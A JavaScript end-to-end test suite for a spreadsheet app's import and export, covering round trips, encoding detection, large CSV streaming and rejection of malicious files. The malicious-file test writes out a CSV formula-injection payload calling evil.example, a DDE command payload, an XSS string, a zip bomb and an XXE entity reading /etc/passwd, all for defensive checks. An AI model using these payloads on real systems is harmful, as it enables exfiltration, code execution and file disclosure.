// 端到端：文件导入导出（CSV/TSV/XLSX/JSON 往返、编码探测、恶意文件、大文件流式导入）
import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { execFileSync, spawnSync } from 'node:child_process';
import { launch, openPage, blank, clickCell, enter, fillGrid, val, formula, text, styleOf, selectRange, runAction, csp, root, skipReason } from './helper.mjs';

const hasPython = spawnSync('python3', ['--version']).status === 0;

/** 触发导出动作并拿到下载的文件路径 */
async function exportFile(env, page, action, confirm) {
  const [dl] = await Promise.all([page.waitForEvent('download'), (async () => { await runAction(page, action); if (confirm) { await page.waitForSelector('.dialog'); await confirm(); } })()]);
  const file = path.join(env.tmp, Date.now() + '-' + dl.suggestedFilename());
  await dl.saveAs(file);
  return file;
}
/** 通过导入对话框导入文件，等新文档就绪 */
async function importFile(page, file, opts = {}) {
  const before = await page.evaluate(() => (window.gridcraft.doc ? window.gridcraft.doc.id : null));
  await runAction(page, 'importFile');
  await page.waitForSelector('.dialog input[type=file]');
  await page.setInputFiles('.dialog input[type=file]', file);
  if (opts.formulas) await page.check('.dialog label.check input');
  if (opts.encoding) await page.selectOption('.dialog select >> nth=1', opts.encoding);
  await page.click('.dialog .btn.primary');
  if (opts.expectError) { await page.waitForSelector('.toast.error', { timeout: 60000 }); return; }
  await page.waitForFunction((b) => window.gridcraft.doc && window.gridcraft.doc.id !== b && !document.querySelector('.dialog-backdrop'), before, { timeout: 180000 });
  await page.evaluate(() => window.gridcraft.whenCalculated());
}
const snapshot = (page) => page.evaluate(async () => {
  const app = window.gridcraft; await app.whenCalculated();
  return app.wb.sheets.map((sh) => { const ext = sh.extent(); const cells = []; for (let r = 0; r < ext.rows; r++) for (let c = 0; c < ext.cols; c++) { const s = sh.get(r, c); const v = sh.valueAt(r, c); if (v !== null || s !== undefined) cells.push([r, c, v && v.e ? v.e : v, s && s.f ? s.f : null, JSON.stringify(app.wb.styles[sh.styleAt(r, c)] || {})]); } return { name: sh.name, cells, merges: sh.merges, freeze: sh.freeze, colW: [...sh.colW] }; });
});

test('文件导入导出', { skip: skipReason, timeout: 400000 }, async (t) => {
  const env = await launch();
  t.after(() => env.stop());
  const { page, errors } = await openPage(env);
  await blank(page);

  // 准备一份有代表性的文档
  await fillGrid(page, 'A1', [['Item', 'Qty', 'Price', 'Total', 'When'], ['Widget, "large"', 3, 1234.5, '=B2*C2', 45356], ['日本語 テキスト', 0.5, 0.25, '=B3*C3', 45357.5], ['=1+1', -2, 1e-7, '=SUM(D2:D3)', ''], ['multi\nline', true, '', '=IF(B5,"yes","no")', ''], ['+cmd', '=1/0', '', '=XLOOKUP(3,B2:B4,A2:A4,"none")', '']]);
  await selectRange(page, 'A1', 'E1'); await runAction(page, 'bold'); await runAction(page, 'fillColor', '#ffe599'); await runAction(page, 'alignCenter');
  await selectRange(page, 'C2', 'D4'); await runAction(page, 'fmtUSD');
  await selectRange(page, 'E2', 'E3'); await runAction(page, 'fmtDate');
  await clickCell(page, 'B3'); await runAction(page, 'fmtPercent');
  await selectRange(page, 'A8', 'C9'); await runAction(page, 'mergeToggle');
  await enter(page, 'A8', 'merged');
  await page.evaluate(() => { const app = window.gridcraft; app.run('w', (tx) => { tx.do({ t: 'rc', sh: app.sheet.id, k: 'colW', idx: [0], val: 180 }); }); });
  await runAction(page, 'freezeRow1');
  await runAction(page, 'insertSheet');
  await page.evaluate(() => { const app = window.gridcraft; app.run('n', (tx) => tx.do({ t: 'meta', sh: app.sheet.id, k: 'name', v: 'Data & 数据' })); });
  await fillGrid(page, 'A1', [[1, "='Sheet1'!D4*2"], [2, '=SUM(A1:A2)']]);
  await page.evaluate(() => window.gridcraft.switchSheet(window.gridcraft.wb.sheets[0].id));
  const orig = await snapshot(page);
  assert.equal(orig[0].cells.find((c) => c[0] === 1 && c[1] === 3)[2], 3703.5);

  await t.test('XLSX 导出：Python zipfile+XML 独立校验结构，再导入后内容一致', async () => {
    const file = await exportFile(env, page, 'exportXlsx');
    assert.equal(fs.readFileSync(file).subarray(0, 2).toString(), 'PK');
    if (hasPython) {
      const out = JSON.parse(execFileSync('python3', ['-I', path.join(root, 'tests', 'verify_xlsx.py'), file], { encoding: 'utf8' }));
      assert.equal(out.sheets.length, 2); assert.equal(out.sheets[0].merges, 1); assert.ok(out.sheets[0].formulas >= 5); assert.deepEqual(out.sheets.map((s) => s.name), ['Sheet1', 'Data & 数据']);
    } else t.diagnostic('未找到 python3，跳过独立结构校验');
    await importFile(page, file);
    const back = await snapshot(page);
    assert.deepEqual(back.map((s) => s.name), orig.map((s) => s.name));
    for (let i = 0; i < orig.length; i++) {
      assert.deepEqual(back[i].cells, orig[i].cells, '工作表 ' + orig[i].name);
      assert.deepEqual(back[i].merges, orig[i].merges); assert.deepEqual(back[i].freeze, orig[i].freeze);
    }
    assert.deepEqual(back[0].colW, [[0, 180]]);
    assert.equal(await val(page, 'D2'), 3703.5); assert.equal(await text(page, 'E2'), '3/5/2024');
  });

  await t.test('GridCraft JSON 导出再导入完全一致', async () => {
    const file = await exportFile(env, page, 'exportJson');
    const doc = JSON.parse(fs.readFileSync(file, 'utf8'));
    assert.equal(doc.format, 'gridcraft'); assert.equal(doc.version, 2);
    await importFile(page, file);
    assert.deepEqual(await snapshot(page), orig.map((s, i) => ({ ...s, colW: i === 0 ? [[0, 180]] : [] })));
  });

  await t.test('CSV 导出（带 BOM 与公式注入防护）再导入，取值一致', async () => {
    const file = await exportFile(env, page, 'exportCsv', () => page.click('.dialog .btn.primary'));
    const buf = fs.readFileSync(file);
    assert.deepEqual([...buf.subarray(0, 3)], [0xef, 0xbb, 0xbf]);
    const csv = buf.toString('utf8');
    assert.match(csv, /"Widget, ""large""",3,1234\.5,3703\.5,3\/5\/2024\r\n/);
    assert.match(csv, /\r\n'\+cmd,#DIV\/0!/); // 危险前缀被加上单引号
    assert.match(csv, /"multi\nline",TRUE/);
    await importFile(page, file);
    const vals = await page.evaluate(() => { const sh = window.gridcraft.sheet; const out = []; for (let r = 0; r < 6; r++) { const row = []; for (let c = 0; c < 5; c++) row.push(sh.valueAt(r, c)); out.push(row); } return out; });
    assert.deepEqual(vals, [['Item', 'Qty', 'Price', 'Total', 'When'], ['Widget, "large"', 3, 1234.5, 3703.5, 45356], ['日本語 テキスト', 0.5, 0.25, 0.125, 45357], [2, -2, 1e-7, 3703.625, null], ['multi\nline', true, null, 'yes', null], ['+cmd', '#DIV/0!', null, 'Widget, "large"', null]]); // CSV 导出的是显示值：日期格式的单元格丢失时间部分
    assert.equal(await text(page, 'E2'), '3/5/2024');
  });

  await t.test('TSV 导出再导入', async () => {
    const file = await exportFile(env, page, 'exportTsv', async () => { await page.uncheck('.dialog label.check input'); await page.click('.dialog .btn.primary'); });
    const tsv = fs.readFileSync(file, 'utf8');
    assert.match(tsv, /Item\tQty\tPrice/); assert.match(tsv, /\r\n\+cmd\t/);
    await importFile(page, file);
    assert.equal(await val(page, 'A2'), 'Widget, "large"'); assert.equal(await val(page, 'C2'), 1234.5); assert.equal(await val(page, 'A6'), '+cmd');
  });

  await t.test('CSV 编码探测：UTF-8 BOM、Shift_JIS、GBK；分隔符探测', async () => {
    const hex = (h) => Buffer.from(h, 'hex');
    const sjis = path.join(env.tmp, 'sjis.csv'); fs.writeFileSync(sjis, hex('93fa967b8cea2c94848fe30d0a82b182f182c982bf82cd2c3130300d0a'));
    await importFile(page, sjis);
    assert.equal(await val(page, 'A1'), '日本語'); assert.equal(await val(page, 'B1'), '売上'); assert.equal(await val(page, 'A2'), 'こんにちは'); assert.equal(await val(page, 'B2'), 100);
    assert.equal(await page.inputValue('#doc-name'), 'sjis');
    const gbk = path.join(env.tmp, 'gbk.csv'); fs.writeFileSync(gbk, hex('d6d0cec43bcffacadbb6ee0d0ac4e3bac33b3130302c350d0a'));
    await importFile(page, gbk);
    assert.equal(await val(page, 'A1'), '中文'); assert.equal(await val(page, 'B1'), '销售额'); assert.equal(await val(page, 'B2'), '100,5'); // 分号分隔
    const bom = path.join(env.tmp, 'bom.csv'); fs.writeFileSync(bom, Buffer.concat([hex('efbbbf'), Buffer.from('名前,値\n"a ""q""",007\n2024-01-05,1e3\n')]));
    await importFile(page, bom);
    assert.equal(await val(page, 'A1'), '名前'); assert.equal(await val(page, 'A2'), 'a "q"'); assert.equal(await val(page, 'B2'), '007'); assert.equal(await text(page, 'A3'), '1/5/2024'); assert.equal(await val(page, 'B3'), 1000);
    // 手动指定编码（故意把 GBK 文件按 Shift_JIS 读）：不崩溃，得到乱码文本
    await importFile(page, gbk, { encoding: 'shift_jis' });
    assert.equal(typeof await val(page, 'A1'), 'string');
  });

  await t.test('不可信文件：默认不执行 CSV 中的公式；恶意/损坏文件被拒绝且应用继续可用', async () => {
    const evil = path.join(env.tmp, 'evil.csv');
    fs.writeFileSync(evil, '"=HYPERLINK(""http://evil.example/?""&A2,""click"")",=cmd|\' /C calc\'!A0,"<img src=x onerror=""window.__xss=1"">"\n=1+1,@SUM(1),-2+3\n');
    await importFile(page, evil);
    assert.equal(await val(page, 'A1'), '=HYPERLINK("http://evil.example/?"&A2,"click")'); assert.equal(await formula(page, 'A1'), null);
    assert.equal(await val(page, 'C1'), '<img src=x onerror="window.__xss=1">'); assert.equal(await val(page, 'A2'), '=1+1');
    await importFile(page, evil, { formulas: true });
    assert.equal(await val(page, 'A1'), 'click'); assert.equal(await val(page, 'A2'), 2); assert.ok(String(await val(page, 'B1')).startsWith('#'));
    assert.equal(await page.evaluate(() => window.__xss), undefined);
    const good = await page.evaluate(() => window.gridcraft.doc.id);
    // zip 炸弹：1 个条目解压后 600MB
    const bombPath = path.join(env.tmp, 'bomb.xlsx');
    const bomb = await page.evaluate(async () => { const z = await import('./src/core/zip.js'); const enc = new TextEncoder(); const big = new Uint8Array(450 * 1024 * 1024); const files = [{ name: 'xl/workbook.xml', data: enc.encode('<workbook><sheets><sheet name="S" r:id="rId1"/></sheets></workbook>') }, { name: 'xl/_rels/workbook.xml.rels', data: enc.encode('<Relationships><Relationship Id="rId1" Target="worksheets/sheet1.xml"/></Relationships>') }, { name: 'xl/worksheets/sheet1.xml', data: big }]; const out = await z.zip(files); return Array.from(out); });
    fs.writeFileSync(bombPath, Buffer.from(bomb));
    assert.ok(bomb.length < 2 * 1024 * 1024, '炸弹文件本身很小');
    await importFile(page, bombPath, { expectError: true });
    const xxe = path.join(env.tmp, 'xxe.xlsx');
    const xxeBytes = await page.evaluate(async () => { const z = await import('./src/core/zip.js'); const enc = new TextEncoder(); return Array.from(await z.zip([{ name: 'xl/workbook.xml', data: enc.encode('<?xml version="1.0"?><!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]><workbook><sheets><sheet name="&e;" r:id="rId1"/></sheets></workbook>') }])); });
    fs.writeFileSync(xxe, Buffer.from(xxeBytes));
    await page.evaluate(() => document.querySelectorAll('.toast').forEach((x) => x.remove()));
    await importFile(page, xxe, { expectError: true });
    const junk = path.join(env.tmp, 'junk.xlsx'); fs.writeFileSync(junk, Buffer.from('this is not a zip file at all'));
    await page.evaluate(() => document.querySelectorAll('.toast').forEach((x) => x.remove()));
    await importFile(page, junk, { expectError: true });
    const badJson = path.join(env.tmp, 'bad.json'); fs.writeFileSync(badJson, '{"format":"gridcraft","version":999}');
    await page.evaluate(() => document.querySelectorAll('.toast').forEach((x) => x.remove()));
    await importFile(page, badJson, { expectError: true });
    assert.match(await page.textContent('.toast.error'), /newer version/);
    // 失败的导入不影响当前文档，仍可继续编辑和计算
    assert.equal(await page.evaluate(() => window.gridcraft.doc.id), good);
    await page.keyboard.press('Escape');
    await enter(page, 'E5', '=A2*21');
    assert.equal(await val(page, 'E5'), 42);
  });

  await t.test('大 CSV（约 20 万行）流式导入：有进度、界面不冻结、导入后可计算', async () => {
    const big = path.join(env.tmp, 'big.csv');
    const fd = fs.openSync(big, 'w');
    let chunk = 'id,name,amount,date,flag\n';
    const N = 200000;
    for (let i = 1; i <= N; i++) { chunk += `${i},客户 ${i % 977},${(i * 7 % 1000) / 4},2024-0${1 + (i % 9)}-1${i % 9},${i % 2 ? 'yes' : 'no'}\n`; if (i % 5000 === 0) { fs.writeSync(fd, chunk); chunk = ''; } }
    fs.writeSync(fd, chunk); fs.closeSync(fd);
    // 导入期间用 rAF 记录主线程最长卡顿
    await page.evaluate(() => { window.__gap = 0; let last = performance.now(); const tick = () => { const n = performance.now(); window.__gap = Math.max(window.__gap, n - last); last = n; window.__raf = requestAnimationFrame(tick); }; tick(); });
    const t0 = Date.now();
    await importFile(page, big);
    const ms = Date.now() - t0;
    const gap = await page.evaluate(() => { cancelAnimationFrame(window.__raf); return window.__gap; });
    assert.equal(await page.evaluate(() => window.gridcraft.sheet.rows.length), N + 1);
    assert.equal(await val(page, 'A200001'), N); assert.equal(await val(page, 'B2'), '客户 1'); assert.equal(await text(page, 'D2'), '2/11/2024');
    await enter(page, 'G1', '=SUM(A:A)'); await enter(page, 'G2', '=COUNTIF(E:E,"yes")'); await enter(page, 'G3', '=VLOOKUP(150000,A:C,3,FALSE)');
    assert.equal(await val(page, 'G1'), N * (N + 1) / 2); assert.equal(await val(page, 'G2'), N / 2); assert.equal(await val(page, 'G3'), (150000 * 7 % 1000) / 4);
    t.diagnostic(`20 万行 CSV（${(fs.statSync(big).size / 1048576).toFixed(1)} MB）导入耗时 ${ms} ms，期间主线程最长卡顿 ${gap.toFixed(0)} ms`);
    assert.ok(gap < 1500, `主线程卡顿 ${gap} ms`);
  });

  await t.test('全程没有控制台错误、CSP 违规或对外请求', async () => {
    assert.deepEqual(errors.filter((e) => !/worker:/.test(e)), []);
    assert.deepEqual(await csp(page), []);
    void styleOf;
  });
});
